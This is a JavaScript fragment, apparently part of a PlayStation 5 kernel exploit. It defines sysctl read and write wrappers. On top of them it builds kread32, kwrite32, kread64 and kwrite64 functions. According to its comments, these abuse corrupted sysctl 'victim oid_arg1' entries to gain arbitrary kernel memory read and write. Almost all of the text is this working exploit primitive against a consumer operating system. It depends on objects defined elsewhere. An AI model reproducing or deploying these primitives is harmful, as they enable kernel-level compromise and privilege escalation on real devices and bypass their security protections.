// PS5 sysctl/KARW access boundary (E9/T-904).
function sysctl_read(mib) {
  const out = new Uint32Array(1);
  const len = new Uint32Array([out.byteLength]);

  if (fn.sysctl.invoke(mib.buffer.data(), mib.length, out.buffer.data(), len.buffer.data(), 0, 0) === -1) {
    throw new SyscallError('Unable to sysctl !!');
  }

  if (len[0] !== out.byteLength) {
    throw new Error(`sysctl read mismatch, expected ${out.byteLength} got ${len[0]} !!`);
  }

  return out[0];
}

function sysctl_write(mib, value) {
  const input = new Uint32Array([value]);

  if (fn.sysctl.invoke(mib.buffer.data(), mib.length, 0, 0, input.buffer.data(), input.byteLength) === -1) {
    throw new SyscallError('Unable to sysctl write !!');
  }
}

// restricted to kernel .data due to having control over lower 32bit part of victim oid_arg1
function kread32(lo) {
  if (lo === 0) {
    throw new Error('Empty addr !!');
  }

  sysctl_write(cpus_mib, lo);
  return sysctl_read(maxcpus_mib);
}

// restricted to kernel .data due to having control over lower 32bit part of victim oid_arg1
function kwrite32(lo, value) {
  if (lo === 0) {
    throw new Error('Empty addr !!');
  }

  sysctl_write(cpus_mib, lo);
  sysctl_write(maxcpus_mib, value);
}

// uses 2 masters to control upper and lower part of victim oid_arg1 and achieve arbitrary read
function kread64(addr) {
  if (addr.eq(0)) {
    throw new Error('Empty addr !!');
  }

  sysctl_write(topology_mib, addr.hi);

  sysctl_write(cpus_mib, addr.lo);
  const lo = sysctl_read(maxcpus_mib);

  sysctl_write(cpus_mib, addr.lo + 4);
  const hi = sysctl_read(maxcpus_mib);

  return new BInt(hi, lo);
}

// uses 2 masters to control upper and lower part of victim oid_arg1 and achieve arbitrary write
function kwrite64(addr, value) {
  if (addr.eq(0)) {
    throw new Error('Empty addr !!');
  }

  sysctl_write(topology_mib, addr.hi);

  sysctl_write(cpus_mib, addr.lo);
  sysctl_write(maxcpus_mib, value.lo);

  sysctl_write(cpus_mib, addr.lo + 4);
  sysctl_write(maxcpus_mib, value.hi);
}
